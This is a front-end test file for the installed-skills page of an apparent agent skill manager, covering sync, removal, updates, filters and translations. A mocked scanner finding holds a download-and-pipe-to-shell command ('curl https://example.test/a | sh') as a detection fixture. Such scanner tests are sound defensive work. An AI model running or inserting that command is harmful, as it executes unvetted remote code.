// @vitest-environment jsdom
import { fireEvent, screen, waitFor, within } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import type {
  InstalledOverview,
  InstalledPackage,
  InstalledSkill,
} from '../../../src/core/types.js';
import { resetInstalledStore } from '../../../src/renderer/src/installed-store';
import { Skills } from '../../../src/renderer/src/pages/Skills';
import {
  clearRegistryStatus,
  getCachedRegistryStatus,
} from '../../../src/renderer/src/registry-store';
import { clearRegistryTranslations } from '../../../src/renderer/src/translation-store';
import { renderWithI18n } from './render';

const targets = [
  {
    id: 'claude',
    name: 'Claude Code',
    skillsDir: '/h/.claude/skills',
    exists: true,
    writable: true,
    skillCount: 2,
  },
  {
    id: 'codex',
    name: 'Codex',
    skillsDir: '/h/.codex/skills',
    exists: true,
    writable: true,
    skillCount: 1,
  },
];

const scripts = {
  level: 'scripts' as const,
  capabilities: {
    scripts: 1,
    hooks: 0,
    network: false,
    subprocess: false,
    env: false,
    writes: false,
    credentialPaths: false,
  },
  findings: [],
  summary: { review: 0, notice: 1, info: 0 },
  scannedAt: 'x',
  scannerVersion: 1,
};

const githubCommit = 'a'.repeat(40);

function githubSkill(
  name: string,
  overrides: Partial<InstalledSkill> = {},
): InstalledSkill {
  return {
    name,
    sourcePath: `/cache/${name}`,
    source: {
      kind: 'github',
      repo: 'o/pony',
      path: `skills/${name}`,
      commit: githubCommit,
      registryId: 'pkg-pony',
      url: `https://github.com/o/pony/tree/${githubCommit}/skills/${name}`,
    },
    hash: '1',
    targets: ['claude'],
    installedAt: '2026-12-01T00:00:00.000Z',
    status: 'ok',
    ...overrides,
  };
}

function localSkill(
  name: string,
  overrides: Partial<InstalledSkill> = {},
): InstalledSkill {
  return {
    name,
    sourcePath: `/${name}`,
    source: { kind: 'local', path: `/${name}` },
    hash: '2',
    targets: ['claude'],
    installedAt: '2026-12-02T00:00:00.000Z',
    status: 'ok',
    ...overrides,
  };
}

function overview(): InstalledOverview {
  const pkg: InstalledPackage = {
    id: 'pkg-pony',
    name: 'ponytail',
    version: '1.0.0',
    description: 'Ponytail package',
    source: {
      repo: 'o/pony',
      path: 'packages/pony',
      commit: githubCommit,
      url: 'https://github.com/o/pony',
    },
    skills: [
      githubSkill('pony-a', {
        content: scripts,
        description: 'Creates audit reports',
        registrySkillId: 'pony-a-id',
      }),
      githubSkill('pony-b', {
        targets: ['claude', 'codex'],
        description: 'Reviews changes',
        registrySkillId: 'pony-b-id',
      }),
    ],
    totalSkills: 3,
    targets: ['claude', 'codex'],
    status: 'ok',
    installedAt: '2026-12-02T00:00:00.000Z',
    content: scripts,
    components: {
      commands: 2,
      agents: 1,
      hooks: ['SessionStart'],
      targets: ['claude'],
      installedAt: '2026-12-02T00:00:00.000Z',
    },
    indexed: true,
  };
  return {
    packages: [pkg],
    localSkills: [
      localSkill('alpha', {
        content: scripts,
        description: 'Local alpha description',
      }),
      localSkill('beta', {
        targets: ['codex'],
        status: 'drift',
        installedAt: '2026-12-03T00:00:00.000Z',
        description: 'Local beta description',
      }),
    ],
  };
}

beforeEach(() => {
  clearRegistryTranslations();
  clearRegistryStatus();
  resetInstalledStore();
});

function mockApi(overrides: Record<string, unknown> = {}) {
  window.skillpack = {
    listPackages: vi.fn().mockResolvedValue(overview()),
    registryTranslations: vi
      .fn()
      .mockResolvedValue({ entries: {}, skills: {} }),
    detect: vi.fn().mockResolvedValue(targets),
    inspect: vi.fn().mockResolvedValue({
      path: '/alpha',
      name: 'alpha',
      description: 'Demo skill',
      hash: '2',
    }),
    auditInstalled: vi.fn().mockResolvedValue({
      name: 'alpha',
      sourcePathUsed: '/alpha',
      kind: 'source',
      content: {
        level: 'scripts',
        capabilities: {
          scripts: 1,
          hooks: 0,
          network: false,
          subprocess: false,
          env: false,
          writes: false,
          credentialPaths: false,
        },
        findings: [
          {
            ruleId: 'exec-pipe-shell',
            category: 'execution',
            attention: 'review',
            confidence: 'high',
            file: 'scripts/run.sh',
            line: 3,
            snippet: 'curl https://example.test/a | sh',
            scope: 'script',
          },
        ],
        summary: { review: 1, notice: 0, info: 0 },
        scannedAt: 'x',
        scannerVersion: 1,
      },
    }),
    sync: vi.fn().mockResolvedValue([]),
    skillsUpdate: vi.fn().mockResolvedValue({
      packageId: 'pkg-pony',
      name: 'ponytail',
      ok: true,
      updated: 1,
      skipped: 0,
      failed: 0,
      skills: [],
      warnings: [],
      cacheCleaned: [],
    }),
    remove: vi.fn().mockResolvedValue(undefined),
    registryRemoveComponents: vi.fn().mockResolvedValue({ removed: 2 }),
    openSource: vi.fn().mockResolvedValue(undefined),
    copyText: vi.fn().mockResolvedValue(undefined),
    ...overrides,
  } as never;
}

function renderSkills() {
  return renderWithI18n(
    <MemoryRouter>
      <Skills />
    </MemoryRouter>,
    'en',
  );
}

function enterManage() {
  fireEvent.click(screen.getByRole('button', { name: 'Manage' }));
}

describe('Skills (installed packages)', () => {
  it('groups installed skills into packages collapsed by default', async () => {
    mockApi();
    renderSkills();
    expect(await screen.findByText('ponytail')).toBeInTheDocument();
    expect(screen.getByText('Packages (1)')).toBeInTheDocument();
    expect(screen.getByText('Local skills (2)')).toBeInTheDocument();
    expect(screen.getByText('Installed 2 of 3 skills')).toBeInTheDocument();
    expect(
      screen.queryByRole('button', { name: 'Copy pony-a: /pony-a' }),
    ).not.toBeInTheDocument();
    expect(
      screen.queryByRole('button', { name: 'Copy pony-b: /pony-b' }),
    ).not.toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Expand ponytail' }));
    expect(
      screen.getByRole('button', { name: 'Copy pony-a: /pony-a' }),
    ).toBeInTheDocument();
    expect(
      screen.getByRole('button', { name: 'Copy pony-b: /pony-b' }),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Collapse ponytail' }));
    expect(
      screen.queryByRole('button', { name: 'Copy pony-a: /pony-a' }),
    ).not.toBeInTheDocument();
  });

  it('opens package details from the info button', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    fireEvent.click(
      screen.getByRole('button', { name: 'View ponytail details' }),
    );
    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByText('Ponytail package')).toBeInTheDocument();
    expect(within(dialog).getByText('Version')).toBeInTheDocument();
    expect(within(dialog).getByText('Components')).toBeInTheDocument();
    expect(
      within(dialog).getByText('2 commands · 1 agents · 1 hooks'),
    ).toBeInTheDocument();
    expect(
      within(dialog).getByRole('button', { name: 'Sync package' }),
    ).toBeInTheDocument();
    expect(
      within(dialog).getByRole('button', { name: 'Remove package' }),
    ).toBeInTheDocument();
    expect(
      within(dialog).getByRole('link', { name: 'View in Discover' }),
    ).toBeInTheDocument();
  });

  it('filters packages and local skills from the filter panel', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    expect(screen.queryByLabelText('Agent')).not.toBeInTheDocument();
    const search = screen.getByPlaceholderText(
      'Search packages, skills, or sources',
    );
    fireEvent.change(search, { target: { value: 'pony-b' } });
    expect(screen.getByText('ponytail')).toBeInTheDocument();
    expect(screen.queryByText('alpha')).not.toBeInTheDocument();

    fireEvent.change(search, { target: { value: 'alpha' } });
    expect(screen.queryByText('ponytail')).not.toBeInTheDocument();
    expect(screen.getByText('alpha')).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Filters' }));
    fireEvent.change(search, { target: { value: '' } });
    fireEvent.change(screen.getByLabelText('Agent'), {
      target: { value: 'codex' },
    });
    expect(screen.getByText('ponytail')).toBeInTheDocument();
    expect(screen.queryByText('alpha')).not.toBeInTheDocument();
    expect(screen.getByText('beta')).toBeInTheDocument();

    fireEvent.change(screen.getByLabelText('Agent'), { target: { value: '' } });
    fireEvent.change(screen.getByLabelText('Status'), {
      target: { value: 'drift' },
    });
    expect(screen.getByText('beta')).toBeInTheDocument();
    expect(screen.queryByText('ponytail')).not.toBeInTheDocument();
    expect(screen.queryByText('alpha')).not.toBeInTheDocument();
  });

  it('hides bulk controls until manage mode is enabled', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    expect(screen.queryByLabelText('Select ponytail')).not.toBeInTheDocument();
    expect(
      screen.queryByRole('button', { name: 'Sync selected' }),
    ).not.toBeInTheDocument();

    enterManage();
    expect(screen.getByLabelText('Select ponytail')).toBeInTheDocument();
    expect(screen.getByLabelText('Select all')).toBeInTheDocument();
    fireEvent.click(screen.getByLabelText('Select ponytail'));
    expect(screen.getByText('1 selected')).toBeInTheDocument();
    expect(
      screen.getByRole('button', { name: 'Sync selected' }),
    ).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Done' }));
    expect(screen.queryByLabelText('Select ponytail')).not.toBeInTheDocument();
    expect(screen.queryByText('1 selected')).not.toBeInTheDocument();
  });

  it('checks for store index updates and refreshes from the Installed page', async () => {
    const registryCheckUpdate = vi.fn().mockResolvedValue({
      available: true,
      checkedAt: '2026-12-15T00:00:00Z',
      local: { generatedAt: null, entryCount: 1, indexHash: null },
      remote: {
        generatedAt: '2026-12-15T00:00:00Z',
        entryCount: 2,
        indexHash: 'h',
      },
    });
    const registryRefresh = vi.fn().mockResolvedValue({});
    const registryIndex = vi.fn().mockResolvedValue({
      schemaVersion: 4,
      generatedAt: '2026-12-15T00:00:00Z',
      registryUrl: 'https://example.test/index.json',
      entries: [],
    });
    const listPackages = vi
      .fn()
      .mockResolvedValueOnce(overview())
      .mockResolvedValueOnce(overview());
    mockApi({
      getConfig: vi
        .fn()
        .mockResolvedValue({ registry: { updateCheck: 'daily' } }),
      registryStatus: vi.fn().mockResolvedValue({
        configured: true,
        updateAvailable: false,
        lastCheckedAt: null,
      }),
      registryCheckUpdate,
      registryRefresh,
      registryIndex,
      listPackages,
    });
    renderSkills();
    expect(
      await screen.findByText(/A newer store index is available/),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Refresh index' }));
    await waitFor(() => expect(registryRefresh).toHaveBeenCalledTimes(1));
    await waitFor(() => expect(listPackages).toHaveBeenCalledTimes(2));
  });

  it('shows package updates, calls the update API, and reloads the list', async () => {
    const pending = overview();
    pending.packages[0].updateAvailable = true;
    pending.packages[0].latestCommit = 'c'.repeat(40);
    pending.packages[0].skills[0].updateAvailable = true;
    const settled = overview();
    const listPackages = vi
      .fn()
      .mockResolvedValueOnce(pending)
      .mockResolvedValueOnce(settled);
    const skillsUpdate = vi.fn().mockResolvedValue({
      packageId: 'pkg-pony',
      name: 'ponytail',
      ok: true,
      updated: 1,
      skipped: 0,
      failed: 0,
      skills: [
        {
          name: 'pony-a',
          skillId: 'pony-a-id',
          status: 'updated',
          fromCommit: 'a'.repeat(40),
          toCommit: 'c'.repeat(40),
          targets: [
            {
              targetId: 'claude',
              ok: true,
              message: 'updated',
              path: '/h/.claude/skills/pony-a',
            },
          ],
        },
      ],
      warnings: [],
      cacheCleaned: [],
    });
    mockApi({ listPackages, skillsUpdate });
    renderSkills();
    await screen.findByText('ponytail');
    expect(screen.getAllByText('Update available').length).toBeGreaterThan(0);
    fireEvent.click(screen.getByRole('button', { name: 'Update all (1)' }));
    const dialogs = await screen.findAllByRole('dialog');
    const dialog = dialogs[dialogs.length - 1];
    expect(
      within(dialog).getByText(/Update ponytail to the version/),
    ).toBeInTheDocument();
    fireEvent.click(
      within(dialog).getByRole('button', { name: 'Update package' }),
    );
    await waitFor(() =>
      expect(skillsUpdate).toHaveBeenCalledWith(
        expect.objectContaining({
          packageId: 'pkg-pony',
          confirmRisks: true,
          confirmContent: true,
          jobId: expect.any(String),
        }),
      ),
    );
    expect(await screen.findByText('Update results')).toBeInTheDocument();
    const dialogsAfter = screen.getAllByRole('dialog');
    const reportDialog = dialogsAfter[dialogsAfter.length - 1];
    expect(within(reportDialog).getByText('pony-a')).toBeInTheDocument();
    expect(
      within(reportDialog).getByText('Open sessions may need a refresh'),
    ).toBeInTheDocument();
    expect(
      within(reportDialog).getByText(/\/reload-skills/),
    ).toBeInTheDocument();
    await waitFor(() => expect(listPackages).toHaveBeenCalledTimes(2));
  });

  it('syncs a selected package with all of its installed skills', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    enterManage();
    fireEvent.click(screen.getByLabelText('Select ponytail'));
    fireEvent.click(screen.getByRole('button', { name: 'Sync selected' }));
    await waitFor(() =>
      expect(window.skillpack.sync).toHaveBeenCalledWith({
        skills: [
          { name: 'pony-a', targetIds: ['claude'] },
          { name: 'pony-b', targetIds: ['claude', 'codex'] },
        ],
      }),
    );
  });

  it('asks before overwriting drifted local skills', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('beta');
    enterManage();
    fireEvent.click(screen.getByLabelText('Select beta'));
    fireEvent.click(screen.getByRole('button', { name: 'Sync selected' }));

    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByText(/will be overwritten/)).toBeInTheDocument();
    expect(window.skillpack.sync).not.toHaveBeenCalled();

    fireEvent.click(within(dialog).getByRole('button', { name: 'Sync' }));
    await waitFor(() =>
      expect(window.skillpack.sync).toHaveBeenCalledWith({
        skills: [{ name: 'beta', targetIds: ['codex'] }],
      }),
    );
  });

  it('asks before overwriting drift when syncing from package details', async () => {
    const data = overview();
    data.packages[0].skills[0].status = 'drift';
    mockApi({ listPackages: vi.fn().mockResolvedValue(data) });
    renderSkills();
    await screen.findByText('ponytail');
    fireEvent.click(screen.getByRole('button', { name: 'View ponytail details' }));
    const detail = await screen.findByRole('dialog');
    fireEvent.click(within(detail).getByRole('button', { name: 'Sync package' }));
    expect(
      await screen.findByText(/will be overwritten/),
    ).toBeInTheDocument();
    expect(window.skillpack.sync).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole('button', { name: 'Sync' }));
    await waitFor(() => expect(window.skillpack.sync).toHaveBeenCalled());
  });

  it('asks before overwriting drift when syncing from skill details', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('beta');
    fireEvent.click(screen.getByRole('button', { name: 'View beta details' }));
    const detail = await screen.findByRole('dialog');
    fireEvent.click(within(detail).getByRole('button', { name: 'Sync' }));
    expect(
      await screen.findByText(/will be overwritten/),
    ).toBeInTheDocument();
    expect(window.skillpack.sync).not.toHaveBeenCalled();
  });

  it('keeps a package selected when one of its skills fails to sync', async () => {
    mockApi({
      sync: vi.fn().mockResolvedValue([
        {
          name: 'pony-a',
          targetId: 'claude',
          ok: false,
          message: 'boom',
        },
      ]),
    });
    renderSkills();
    await screen.findByText('ponytail');
    enterManage();
    fireEvent.click(screen.getByLabelText('Select ponytail'));
    fireEvent.click(screen.getByRole('button', { name: 'Sync selected' }));

    expect(await screen.findByText('pony-a: boom')).toBeInTheDocument();
    expect(screen.getByLabelText('Select ponytail')).toBeChecked();
  });

  it('removes a selected package with its skills and components', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    enterManage();
    fireEvent.click(screen.getByLabelText('Select ponytail'));
    fireEvent.click(screen.getByRole('button', { name: 'Remove selected' }));

    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByText('Remove package')).toBeInTheDocument();
    expect(
      within(dialog).getByText(
        'Remove package ponytail with 2 installed skills and its components? Installed files will be deleted from Agent folders. Favorite notes are kept and marked as unavailable.',
      ),
    ).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Remove' }));

    await waitFor(() =>
      expect(window.skillpack.remove).toHaveBeenCalledTimes(2),
    );
    expect(window.skillpack.remove).toHaveBeenCalledWith({
      name: 'pony-a',
      targetIds: ['claude'],
      yes: true,
    });
    expect(window.skillpack.remove).toHaveBeenCalledWith({
      name: 'pony-b',
      targetIds: ['claude', 'codex'],
      yes: true,
    });
    expect(window.skillpack.registryRemoveComponents).toHaveBeenCalledWith({
      packageId: 'pkg-pony',
    });
  });

  it('removes a selected local skill after confirmation', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('alpha');
    enterManage();
    fireEvent.click(screen.getByLabelText('Select alpha'));
    fireEvent.click(screen.getByRole('button', { name: 'Remove selected' }));
    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByText('Remove skill')).toBeInTheDocument();
    expect(
      within(dialog).getByText(
        'Remove alpha from Claude Code? Installed files will be deleted from Agent folders. Favorite notes are kept and marked as unavailable.',
      ),
    ).toBeInTheDocument();
    fireEvent.click(within(dialog).getByRole('button', { name: 'Remove' }));
    await waitFor(() =>
      expect(window.skillpack.remove).toHaveBeenCalledWith({
        name: 'alpha',
        targetIds: ['claude'],
        yes: true,
      }),
    );
  });

  it('opens local skill details with the latest check and source actions', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('alpha');
    fireEvent.click(screen.getByRole('button', { name: 'View alpha details' }));

    const dialog = await screen.findByRole('dialog');
    expect(
      within(dialog).getByText('Local alpha description'),
    ).toBeInTheDocument();
    expect(
      await within(dialog).findByText('Downloads and runs through a shell'),
    ).toBeInTheDocument();

    fireEvent.click(
      within(dialog).getByRole('button', { name: 'Open source folder' }),
    );
    await waitFor(() =>
      expect(window.skillpack.openSource).toHaveBeenCalledWith({
        name: 'alpha',
      }),
    );

    fireEvent.click(within(dialog).getByRole('button', { name: 'Copy path' }));
    await waitFor(() =>
      expect(window.skillpack.copyText).toHaveBeenCalledWith({
        text: '/alpha',
      }),
    );
  });

  it('opens details without copying when the info button is clicked', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('alpha');
    fireEvent.click(screen.getByRole('button', { name: 'View alpha details' }));
    expect(await screen.findByRole('dialog')).toBeInTheDocument();
    expect(window.skillpack.copyText).not.toHaveBeenCalled();
  });

  it('shows a retry state when the list fails', async () => {
    const listPackages = vi
      .fn()
      .mockRejectedValueOnce(new Error('boom'))
      .mockResolvedValue(overview());
    mockApi({ listPackages });
    renderSkills();
    expect(
      await screen.findByText('Could not load this page.'),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Retry' }));
    expect(await screen.findByText('ponytail')).toBeInTheDocument();
    expect(listPackages).toHaveBeenCalledTimes(2);
  });

  it('does not open details when a checkbox handles the key', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('alpha');
    enterManage();
    const checkbox = screen.getByLabelText('Select alpha');
    checkbox.focus();
    fireEvent.keyDown(checkbox, { key: ' ' });
    expect(screen.queryByRole('dialog')).not.toBeInTheDocument();
  });

  it('shows Chinese package and skill descriptions and toggles to English', async () => {
    mockApi({
      registryTranslations: vi.fn().mockResolvedValue({
        entries: { 'pkg-pony': '小马包简介' },
        skills: {
          'pony-a-id': '小马甲技能简介',
          'pony-b-id': '小马乙技能简介',
        },
      }),
    });
    renderWithI18n(
      <MemoryRouter>
        <Skills />
      </MemoryRouter>,
      'zh-CN',
    );
    expect(await screen.findByText('ponytail')).toBeInTheDocument();
    expect(await screen.findByText('小马包简介')).toBeInTheDocument();
    expect(screen.getByText('Local alpha description')).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: '展开 ponytail' }));
    expect(await screen.findByText('小马甲技能简介')).toBeInTheDocument();
    const toggle = screen.getByRole('button', { name: '英文原文' });
    expect(toggle.getAttribute('title')).toContain('机器翻译');

    fireEvent.click(toggle);
    expect(await screen.findByText('Ponytail package')).toBeInTheDocument();
    expect(
      await screen.findByText('Creates audit reports'),
    ).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: '中文译文' }));
    expect(await screen.findByText('小马包简介')).toBeInTheDocument();
  });

  it('searches installed packages by translated descriptions', async () => {
    mockApi({
      registryTranslations: vi.fn().mockResolvedValue({
        entries: { 'pkg-pony': '小马包简介' },
        skills: { 'pony-a-id': '小马甲技能简介' },
      }),
    });
    renderWithI18n(
      <MemoryRouter>
        <Skills />
      </MemoryRouter>,
      'zh-CN',
    );
    await screen.findByText('ponytail');
    const search = screen.getByPlaceholderText('搜索包、技能或来源');
    fireEvent.change(search, { target: { value: '小马甲' } });
    await waitFor(() =>
      expect(screen.getByText('ponytail')).toBeInTheDocument(),
    );
    expect(screen.queryByText('alpha')).not.toBeInTheDocument();

    fireEvent.change(search, { target: { value: '小马包' } });
    await waitFor(() =>
      expect(screen.getByText('ponytail')).toBeInTheDocument(),
    );
  });

  it('copies target-aware invocation commands from the skill row', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    fireEvent.click(screen.getByRole('button', { name: 'Expand ponytail' }));
    fireEvent.click(
      screen.getByRole('button', { name: 'Copy pony-a: /pony-a' }),
    );
    await waitFor(() =>
      expect(window.skillpack.copyText).toHaveBeenCalledWith({
        text: '/pony-a',
      }),
    );

    fireEvent.click(screen.getByText(/Other agents/));
    expect(window.skillpack.copyText).toHaveBeenCalledTimes(1);
    fireEvent.click(screen.getByRole('button', { name: /\$pony-b/ }));
    await waitFor(() =>
      expect(window.skillpack.copyText).toHaveBeenCalledWith({
        text: '$pony-b',
      }),
    );

    fireEvent.click(screen.getByRole('button', { name: 'Copy alpha: /alpha' }));
    await waitFor(() =>
      expect(window.skillpack.copyText).toHaveBeenCalledWith({
        text: '/alpha',
      }),
    );
  });

  it('shows removal details when a target fails and keeps the failed item selected', async () => {
    const remove = vi.fn().mockResolvedValue({
      name: 'alpha',
      ok: false,
      targets: [
        {
          targetId: 'claude',
          installName: 'alpha',
          path: '/h/.claude/skills/alpha',
          ok: false,
          message: 'could not remove: permission denied',
        },
      ],
      warnings: [],
      lockRemoved: false,
      cacheCleaned: [],
    });
    mockApi({ remove });
    renderSkills();
    await screen.findByText('alpha');
    fireEvent.click(screen.getByRole('button', { name: 'View alpha details' }));
    const detail = await screen.findAllByRole('dialog');
    fireEvent.click(
      within(detail[detail.length - 1]).getByRole('button', { name: 'Remove' }),
    );
    const dialogs = await screen.findAllByRole('dialog');
    fireEvent.click(
      within(dialogs[dialogs.length - 1]).getByRole('button', {
        name: 'Remove',
      }),
    );
    expect(await screen.findByText('Removal results')).toBeInTheDocument();
    expect(screen.getByText('Needs attention')).toBeInTheDocument();
    expect(screen.getAllByText(/permission denied/).length).toBeGreaterThan(0);
    expect(screen.getByText('/h/.claude/skills/alpha')).toBeInTheDocument();
  });

  it('copies from the keyboard on a focused skill row', async () => {
    mockApi();
    renderSkills();
    await screen.findByText('ponytail');
    fireEvent.click(screen.getByRole('button', { name: 'Expand ponytail' }));
    const row = screen.getByRole('button', { name: 'Copy pony-a: /pony-a' });
    row.focus();
    fireEvent.keyDown(row, { key: 'Enter' });
    await waitFor(() =>
      expect(window.skillpack.copyText).toHaveBeenCalledWith({
        text: '/pony-a',
      }),
    );
  });

  it('clears cached registry status after an index update check', async () => {
    const registryCheckUpdate = vi.fn().mockResolvedValue({
      available: false,
      checkedAt: '2026-12-16T00:00:00Z',
      local: { generatedAt: null, entryCount: 1, indexHash: null },
      remote: null,
    });
    const registryStatus = vi.fn().mockResolvedValue({
      configured: true,
      updateAvailable: false,
      lastCheckedAt: null,
    });
    mockApi({
      getConfig: vi
        .fn()
        .mockResolvedValue({ registry: { updateCheck: 'daily' } }),
      registryStatus,
      registryCheckUpdate,
    });
    renderSkills();
    await screen.findByText('ponytail');
    await waitFor(() => expect(registryCheckUpdate).toHaveBeenCalled());
    expect(getCachedRegistryStatus()).toBeNull();
  });
});
